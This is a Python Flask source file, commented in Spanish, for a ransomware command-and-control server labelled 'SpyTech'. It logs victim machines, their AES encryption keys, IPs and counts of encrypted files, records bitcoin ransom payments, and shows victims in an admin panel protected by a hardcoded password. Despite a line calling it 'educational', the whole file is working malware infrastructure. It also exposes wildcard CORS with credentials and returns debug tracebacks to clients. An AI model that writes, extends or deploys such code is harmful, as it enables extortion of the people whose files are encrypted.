from flask import Flask, request, jsonify
import sqlite3
from datetime import datetime
import json
import time
import traceback

app = Flask(__name__)

# Configuración
DATABASE_FILE = 'victims.db'
RANSOMWARE_SERVER_IP = '191.168.1.131'
RANSOMWARE_SERVER_PORT = 5555

# Middleware para CORS - MEJORADO
@app.after_request
def after_request(response):
    response.headers.add('Access-Control-Allow-Origin', '*')
    response.headers.add('Access-Control-Allow-Headers', 'Content-Type,Authorization,Accept,User-Agent,Referer')
    response.headers.add('Access-Control-Allow-Methods', 'GET,PUT,POST,DELETE,OPTIONS')
    response.headers.add('Access-Control-Allow-Credentials', 'true')
    return response

@app.route('/api/activate', methods=['OPTIONS'])
@app.route('/api/update', methods=['OPTIONS'])
@app.route('/api/pay_ransom', methods=['OPTIONS'])
def handle_other_options():
    response = jsonify({'status': 'success'})
    response.headers.add('Access-Control-Allow-Origin', '*')
    response.headers.add('Access-Control-Allow-Headers', 'Content-Type,Authorization')
    response.headers.add('Access-Control-Allow-Methods', 'POST,OPTIONS')
    return response

@app.route('/api/stats/<victim_id>', methods=['OPTIONS'])
def handle_stats_options(victim_id=None):
    response = jsonify({'status': 'success'})
    response.headers.add('Access-Control-Allow-Origin', '*')
    response.headers.add('Access-Control-Allow-Headers', 'Content-Type,Authorization')
    response.headers.add('Access-Control-Allow-Methods', 'GET,OPTIONS')
    return response

# Inicializar base de datos
def init_db():
    conn = sqlite3.connect(DATABASE_FILE)
    c = conn.cursor()
    
    c.execute('''CREATE TABLE IF NOT EXISTS ransomware_activations
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  download_id INTEGER DEFAULT NULL,
                  victim_id TEXT UNIQUE,
                  encryption_key TEXT,
                  activation_time TEXT,
                  victim_ip TEXT,
                  hostname TEXT,
                  username TEXT,
                  os_version TEXT,
                  files_encrypted INTEGER DEFAULT 0,
                  ransom_paid BOOLEAN DEFAULT 0,
                  payment_amount REAL DEFAULT 0,
                  payment_date TEXT)''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS ransom_payments
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  activation_id INTEGER,
                  payment_time TEXT,
                  amount REAL,
                  bitcoin_address TEXT,
                  transaction_id TEXT,
                  decryption_key_sent BOOLEAN DEFAULT 0,
                  FOREIGN KEY (activation_id) REFERENCES ransomware_activations (id))''')
    
    conn.commit()
    conn.close()

# Ruta raíz
@app.route('/')
def index():
    return '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>SpyTech C&C Server</title>
        <style>
            body {
                background: #0f172a;
                color: #e2e8f0;
                font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
                margin: 0;
            }
            .container {
                text-align: center;
                padding: 40px;
                background: #1e293b;
                border-radius: 15px;
                box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3);
                max-width: 600px;
            }
            h1 {
                color: #3b82f6;
                margin-bottom: 20px;
            }
            .status {
                background: #10b981;
                color: white;
                padding: 10px 20px;
                border-radius: 20px;
                display: inline-block;
                margin: 20px 0;
                font-weight: bold;
            }
            .endpoints {
                text-align: left;
                background: #334155;
                padding: 20px;
                border-radius: 10px;
                margin-top: 20px;
            }
            .endpoint {
                font-family: monospace;
                background: #0f172a;
                padding: 8px;
                border-radius: 5px;
                margin: 5px 0;
                color: #60a5fa;
            }
            .admin-link {
                display: inline-block;
                margin-top: 20px;
                padding: 12px 24px;
                background: #3b82f6;
                color: white;
                text-decoration: none;
                border-radius: 8px;
                font-weight: bold;
            }
            .admin-link:hover {
                background: #2563eb;
            }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>🕵️ SpyTech Command & Control Server v4.0</h1>
            <div class="status">✅ SERVER RUNNING (CORS FIXED)</div>
            <p>Backend server for SpyTech Pro monitoring software.</p>
            
            <div class="endpoints">
                <h3>📡 Available Endpoints:</h3>
                <div class="endpoint">POST /api/activate - Ransomware activation</div>
                <div class="endpoint">POST /api/update - Update ransomware status</div>
                <div class="endpoint">POST /api/pay_ransom - Simulate ransom payment</div>
                <div class="endpoint">GET /api/stats/&lt;victim_id&gt; - Get victim stats</div>
                <div class="endpoint">GET /admin - Administration panel</div>
            </div>
            
            <a href="/admin?password=spytechadmin123" class="admin-link">🔐 Access Admin Panel</a>
            
            <p style="margin-top: 30px; font-size: 0.9em; color: #94a3b8;">
                For educational purposes only | CORS Fixed | Tracking Enabled
            </p>
        </div>
    </body>
    </html>
    '''

# Endpoint para ransomware activation - VERSIÓN CORREGIDA DEFINITIVA
@app.route('/api/activate', methods=['POST'])
def ransomware_activate():
    try:
        print("\n" + "="*60)
        print("🔥 LLAMADA A /api/activate RECIBIDA")
        print(f"📋 Content-Type: {request.content_type}")
        print(f"📍 Remote IP: {request.remote_addr}")
        
        # Obtener y parsear JSON - Fuerza interpretación como JSON
        data = request.get_json(force=True, silent=True)
        
        if data is None:
            # Si force=True falla, intentar manualmente
            raw_data = request.get_data(as_text=True)
            print(f"⚠️  Falló get_json(force=True), intentando parsear: {raw_data[:200]}...")
            try:
                data = json.loads(raw_data)
            except:
                data = {}
        
        print(f"📊 Datos recibidos: {json.dumps(data, indent=2)}")
        
        # VERSIÓN ROBUSTA: extraer victim_id correctamente
        victim_id = None
        hostname = 'Unknown'
        os_info = 'Unknown'
        files_encrypted = 0
        aes_key = f"DEFAULT_KEY_{int(time.time())}"
        bytes_encrypted = 0
        users_affected = 0
        files_partial = 0
        
        # Caso 1: Datos con estructura pwned_report (tu ransomware actual)
        if data and 'pwned_report' in data:
            print("✅ Estructura 'pwned_report' detectada")
            report = data['pwned_report']
            victim_id = report.get('victim_id')
            
            # Extraer system_info
            system_info = report.get('system_info', {})
            hostname = system_info.get('hostname', 'Unknown')
            os_info = system_info.get('os', 'Unknown')
            
            # Extraer attack_stats
            attack_stats = report.get('attack_stats', {})
            files_encrypted = attack_stats.get('files_encrypted', 0)
            bytes_encrypted = attack_stats.get('bytes_encrypted', 0)
            aes_key = attack_stats.get('aes_key', aes_key)
            users_affected = attack_stats.get('users_affected', 0)
            files_partial = attack_stats.get('files_partial', 0)
            
        # Caso 2: Datos directos (estructura antigua - compatibilidad)
        elif data and 'victim_id' in data:
            print("✅ Estructura directa detectada")
            victim_id = data.get('victim_id')
            hostname = data.get('hostname', 'Unknown')
            os_info = data.get('os_info', 'Unknown')
            files_encrypted = data.get('files_encrypted', 0)
            aes_key = data.get('aes_key', aes_key)
            bytes_encrypted = data.get('bytes_encrypted', 0)
        
        # Validar que tenemos victim_id
        if not victim_id:
            print("❌ ERROR: No se encontró victim_id en ninguna estructura")
            return jsonify({
                'status': 'error', 
                'message': 'victim_id is required',
                'hint': 'Enviar en nivel raíz o dentro de pwned_report',
                'received_data': data
            }), 400
        
        print(f"✅ Victim ID extraído: {victim_id}")
        print(f"🔥 DATOS PROCESADOS:")
        print(f"   Victim ID: {victim_id}")
        print(f"   Hostname: {hostname}")
        print(f"   OS: {os_info}")
        print(f"   Files: {files_encrypted}")
        print(f"   Bytes: {bytes_encrypted}")
        print(f"   Key: {aes_key[:20]}...")
        print(f"   Users: {users_affected}")
        print(f"   Partial: {files_partial}")
        
        # Insertar en base de datos
        conn = sqlite3.connect(DATABASE_FILE)
        c = conn.cursor()
        
        try:
            c.execute('''INSERT INTO ransomware_activations
                         (victim_id, encryption_key, activation_time,
                          victim_ip, hostname, username, os_version, files_encrypted)
                         VALUES (?, ?, ?, ?, ?, ?, ?, ?)''',
                      (victim_id, aes_key, datetime.now().isoformat(),
                       request.remote_addr, hostname, 'Unknown', os_info, files_encrypted))
            
            activation_id = c.lastrowid
            conn.commit()
            print(f"✅ Activación registrada. ID: {activation_id}")
            
        except sqlite3.IntegrityError:
            # Si ya existe, obtener el ID existente
            print("⚠️  Victim ID ya existe, obteniendo ID...")
            c.execute('SELECT id FROM ransomware_activations WHERE victim_id = ?', (victim_id,))
            row = c.fetchone()
            activation_id = row[0] if row else 0
            print(f"✅ Victim ID ya existe. ID: {activation_id}")
            conn.commit()
        except Exception as db_error:
            print(f"❌ Error en DB: {db_error}")
            activation_id = 0
            conn.rollback()
        
        conn.close()
        
        # Respuesta exitosa
        response = {
            'status': 'success',
            'activation_id': activation_id,
            'message': 'Ransomware activated successfully',
            'timestamp': datetime.now().isoformat()
        }
        
        print(f"✅ Respuesta enviada: {json.dumps(response, indent=2)}")
        print("=" * 60)
        
        return jsonify(response)
    
    except Exception as e:
        print(f"❌ Error crítico en /api/activate: {e}")
        traceback.print_exc()
        return jsonify({
            'status': 'error', 
            'message': 'Internal server error',
            'debug': str(e)
        }), 500

# Endpoint para obtener estadísticas de una víctima - VERSIÓN CORREGIDA
@app.route('/api/stats/<victim_id>')
def get_victim_stats(victim_id):
    try:
        print(f"\n📊 Solicitando stats para victim_id: {victim_id}")
        
        conn = sqlite3.connect(DATABASE_FILE)
        c = conn.cursor()
        
        # PRIMERO: Verificar estructura de la tabla
        c.execute("PRAGMA table_info(ransomware_activations)")
        columns = c.fetchall()
        column_names = [col[1] for col in columns]
        print(f"📋 Columnas disponibles: {column_names}")
        
        # Buscar la activación con manejo seguro
        c.execute('''SELECT * FROM ransomware_activations WHERE victim_id = ?''', (victim_id,))
        row = c.fetchone()
        
        if not row:
            print(f"❌ Victim ID no encontrado: {victim_id}")
            conn.close()
            return jsonify({
                'status': 'error',
                'message': 'Victim ID not found',
                'victim_id': victim_id,
                'hint': 'Check /admin panel for existing victims'
            }), 404
        
        print(f"✅ Datos encontrados. Longitud de fila: {len(row)}")
        
        # Buscar pagos asociados
        c.execute('''SELECT COUNT(*), SUM(amount) FROM ransom_payments 
                     WHERE activation_id = ?''', (row[0],))
        payment_data = c.fetchone()
        payment_count = payment_data[0] or 0
        total_paid = payment_data[1] or 0.0
        
        conn.close()
        
        # Crear diccionario con nombres de campo claros
        # Índices según tu estructura de tabla:
        # 0:id, 1:download_id, 2:victim_id, 3:encryption_key, 4:activation_time,
        # 5:victim_ip, 6:hostname, 7:username, 8:os_version, 9:?, 10:files_encrypted...
        
        stats = {
            'status': 'success',
            'victim_info': {
                'victim_id': row[2] if len(row) > 2 else 'Unknown',
                'hostname': row[6] if len(row) > 6 else 'Unknown',
                'username': row[7] if len(row) > 7 else 'Unknown',
                'os_version': row[8] if len(row) > 8 else 'Unknown',
                'victim_ip': row[5] if len(row) > 5 else 'Unknown',
                'activation_time': row[4] if len(row) > 4 else 'Unknown',
                'encryption_key': row[3] if len(row) > 3 else 'No key'
            },
            'attack_stats': {
                'files_encrypted': row[10] if len(row) > 10 else 0,
                'ransom_paid': bool(row[11]) if len(row) > 11 else False,
                'payment_amount': row[12] if len(row) > 12 else 0.0,
                'payment_date': row[13] if len(row) > 13 else None
            },
            'payment_stats': {
                'total_payments': payment_count,
                'total_amount': total_paid
            },
            'database_info': {
                'activation_id': row[0],
                'download_id': row[1] if len(row) > 1 else None,
                'row_length': len(row),
                'columns_count': len(columns),
                'column_names': column_names
            }
        }
        
        print(f"✅ Stats procesados para {victim_id}")
        print(f"   Hostname: {stats['victim_info']['hostname']}")
        print(f"   Files: {stats['attack_stats']['files_encrypted']}")
        
        return jsonify(stats)
        
    except Exception as e:
        print(f"❌ Error en /api/stats: {e}")
        traceback.print_exc()
        return jsonify({
            'status': 'error',
            'message': str(e),
            'traceback': traceback.format_exc()
        }), 500

# Endpoint para actualizar estado
@app.route('/api/update', methods=['POST'])
def update_status():
    try:
        data = request.get_json() or {}
        print(f"📤 Update recibido: {json.dumps(data, indent=2)}")
        
        conn = sqlite3.connect(DATABASE_FILE)
        c = conn.cursor()
        
        if 'victim_id' in data:
            c.execute('''UPDATE ransomware_activations 
                         SET files_encrypted = ?
                         WHERE victim_id = ?''',
                      (data.get('files_encrypted', 0), data['victim_id']))
            
            conn.commit()
        
        conn.close()
        return jsonify({'status': 'success'})
    
    except Exception as e:
        print(f"❌ Error en update: {e}")
        return jsonify({'status': 'error', 'message': str(e)}), 500

# Endpoint para pagar rescate
@app.route('/api/pay_ransom', methods=['POST'])
def pay_ransom():
    try:
        data = request.get_json() or {}
        print(f"💰 Pago recibido: {json.dumps(data, indent=2)}")
        
        conn = sqlite3.connect(DATABASE_FILE)
        c = conn.cursor()
        
        if 'activation_id' in data:
            c.execute('''UPDATE ransomware_activations 
                         SET ransom_paid = 1,
                             payment_amount = ?,
                             payment_date = ?
                         WHERE id = ?''',
                      (data.get('amount', 100), 
                       datetime.now().isoformat(),
                       data['activation_id']))
            
            # Registrar pago
            c.execute('''INSERT INTO ransom_payments
                         (activation_id, payment_time, amount, bitcoin_address)
                         VALUES (?, ?, ?, ?)''',
                      (data['activation_id'],
                       datetime.now().isoformat(),
                       data.get('amount', 100),
                       data.get('bitcoin_address', '')))
            
            conn.commit()
        
        conn.close()
        return jsonify({
            'status': 'success',
            'decryption_key': 'MOCK_DECRYPTION_KEY_12345'
        })
    
    except Exception as e:
        print(f"❌ Error en pago: {e}")
        return jsonify({'status': 'error', 'message': str(e)}), 500

# Panel de administración
@app.route('/admin')
def admin_panel():
    password = request.args.get('password', '')
    if password != 'spytechadmin123':
        return "Acceso denegado", 403
    
    conn = sqlite3.connect(DATABASE_FILE)
    c = conn.cursor()
    
    try:
        c.execute("SELECT COUNT(*) FROM ransomware_activations")
        total_activations = c.fetchone()[0]
    except:
        total_activations = 0
    
    try:
        c.execute("SELECT COUNT(*) FROM ransom_payments")
        total_payments = c.fetchone()[0]
    except:
        total_payments = 0
    
    try:
        c.execute('''SELECT ra.* 
                     FROM ransomware_activations ra
                     ORDER BY ra.activation_time DESC LIMIT 10''')
        activations = c.fetchall()
    except:
        activations = []
    
    conn.close()
    
    html = f'''
    <!DOCTYPE html>
    <html>
    <head>
        <title>SpyTech Admin</title>
        <style>
            body {{
                background: #0f172a;
                color: #e2e8f0;
                font-family: Arial, sans-serif;
                padding: 20px;
            }}
            .container {{
                max-width: 1400px;
                margin: 0 auto;
            }}
            h1 {{
                color: #3b82f6;
            }}
            h2 {{
                color: #60a5fa;
                margin-top: 40px;
                padding-bottom: 10px;
                border-bottom: 2px solid #334155;
            }}
            .stats {{
                display: flex;
                gap: 20px;
                margin: 30px 0;
                flex-wrap: wrap;
            }}
            .stat {{
                background: #1e293b;
                padding: 20px;
                border-radius: 10px;
                text-align: center;
                flex: 1;
                min-width: 200px;
            }}
            .stat-number {{
                font-size: 2.5em;
                font-weight: bold;
                color: #60a5fa;
                margin-bottom: 10px;
            }}
            table {{
                width: 100%;
                border-collapse: collapse;
                margin-top: 20px;
                background: #1e293b;
                border-radius: 10px;
                overflow: hidden;
            }}
            th {{
                background: #334155;
                padding: 15px;
                text-align: left;
                font-weight: 600;
            }}
            td {{
                padding: 12px 15px;
                border-bottom: 1px solid #334155;
            }}
            tr:hover {{
                background: #2d3748;
            }}
            .badge {{
                padding: 4px 12px;
                border-radius: 20px;
                font-size: 0.9em;
                display: inline-block;
            }}
            .windows {{ background: #0078d6; color: white; }}
            .linux {{ background: #333; color: white; }}
            .mac {{ background: #999; color: white; }}
            .android {{ background: #3ddc84; color: black; }}
            .warning {{ background: #f59e0b; color: black; }}
            .success {{ background: #10b981; color: white; }}
            .danger {{ background: #ef4444; color: white; }}
            .victim-link {{
                color: #60a5fa;
                text-decoration: none;
            }}
            .victim-link:hover {{
                text-decoration: underline;
            }}
            .debug-link {{
                display: inline-block;
                margin-top: 20px;
                padding: 10px 20px;
                background: #8b5cf6;
                color: white;
                text-decoration: none;
                border-radius: 8px;
                font-weight: bold;
            }}
            .debug-link:hover {{
                background: #7c3aed;
            }}
            .os-stats {{
                display: flex;
                flex-wrap: wrap;
                gap: 15px;
                margin: 20px 0;
            }}
            .os-stat {{
                background: #1e293b;
                padding: 15px;
                border-radius: 8px;
                text-align: center;
                min-width: 120px;
            }}
            .refresh-btn {{
                display: inline-block;
                margin-left: 20px;
                padding: 8px 16px;
                background: #3b82f6;
                color: white;
                text-decoration: none;
                border-radius: 5px;
                font-size: 0.9em;
            }}
            .refresh-btn:hover {{
                background: #2563eb;
            }}
        </style>
    </head>
    <body>
        <div class="container">
            <h1>🕵️ SpyTech Admin Panel v4.0</h1>
            <p style="color: #94a3b8;">Educational demonstration only | CORS Fixed</p>
            
            <div style="margin: 20px 0;">
                <a href="/admin?password=spytechadmin123" class="refresh-btn">🔄 Actualizar</a>
            </div>
            
            <h2>📊 Estadísticas Generales</h2>
            <div class="stats">
                <div class="stat">
                    <div class="stat-number">{total_activations}</div>
                    <div>Activaciones Ransomware</div>
                </div>
                <div class="stat">
                    <div class="stat-number">{total_payments}</div>
                    <div>Pagos Simulados</div>
                </div>
            </div>
            
            <h2 style="margin-top: 40px;">🔥 Activaciones Recientes</h2>
            <table>
                <tr>
                    <th>ID</th>
                    <th>Victim ID</th>
                    <th>Hostname</th>
                    <th>IP</th>
                    <th>Archivos</th>
                    <th>Estado</th>
                    <th>Acciones</th>
                </tr>
    '''
    
    if activations:
        for act in activations:
            victim_id = act[2] if len(act) > 2 else 'N/A'
            hostname = act[6] if len(act) > 6 else 'Unknown'
            victim_ip = act[5] if len(act) > 5 else 'N/A'
            files = act[10] if len(act) > 10 else 0
            paid = act[11] if len(act) > 11 else 0
            
            status_class = 'danger'
            status_text = 'ACTIVE'
            if paid:
                status_class = 'success'
                status_text = 'PAID'
            
            html += f'''
                <tr>
                    <td>#{act[0]}</td>
                    <td><code>{victim_id}</code></td>
                    <td>{hostname}</td>
                    <td><code>{victim_ip}</code></td>
                    <td>{files}</td>
                    <td><span class="badge {status_class}">{status_text}</span></td>
                    <td>
                        <a href="/api/stats/{victim_id}" class="victim-link" target="_blank">Ver Stats</a>
                    </td>
                </tr>
            '''
    else:
        html += '''
                <tr>
                    <td colspan="7" style="text-align: center; padding: 40px;">
                        No hay activaciones
                    </td>
                </tr>
        '''
    
    html += f'''
            </table>
            
            <div style="margin-top: 40px; background: #1e293b; padding: 20px; border-radius: 10px;">
                <h3>🔧 API Endpoints</h3>
                <p><code>GET /api/stats/&lt;victim_id&gt;</code> - Obtener estadísticas detalladas de una víctima</p>
                <p><code>POST /api/activate</code> - Registrar nueva activación de ransomware</p>
                <p><code>POST /api/update</code> - Actualizar estadísticas</p>
                <p><code>POST /api/pay_ransom</code> - Simular pago de rescate</p>
            </div>
            
            <p style="margin-top: 30px; color: #64748b; text-align: center;">
                Última actualización: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}<br>
                Servidor: {RANSOMWARE_SERVER_IP}:{RANSOMWARE_SERVER_PORT}<br>
                Base de datos: {DATABASE_FILE}
            </p>
        </div>
    </body>
    </html>
    '''
    
    return html

if __name__ == '__main__':
    init_db()
    
    print("=" * 60)
    print("🔥 SPYTECH C&C SERVER v4.0 - CORS FIXED")
    print("=" * 60)
    print("✅ CORS habilitado (Headers mejorados)")
    print("✅ Base de datos lista")
    print("✅ Endpoints activos:")
    print("   • POST /api/activate  (compatible con pwned_report)")
    print("   • POST /api/update")
    print("   • POST /api/pay_ransom")
    print("   • GET  /api/stats/<victim_id>  (error handling mejorado)")
    print("   • GET  /admin")
    print("=" * 60)
    print(f"🖥️  Servidor: http://0.0.0.0:5000")
    print(f"📊 Admin: http://localhost:5000/admin?password=spytechadmin123")
    print("=" * 60)
    print("📡 Esperando conexiones del frontend y ransomware...")
    print("=" * 60)
    
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)
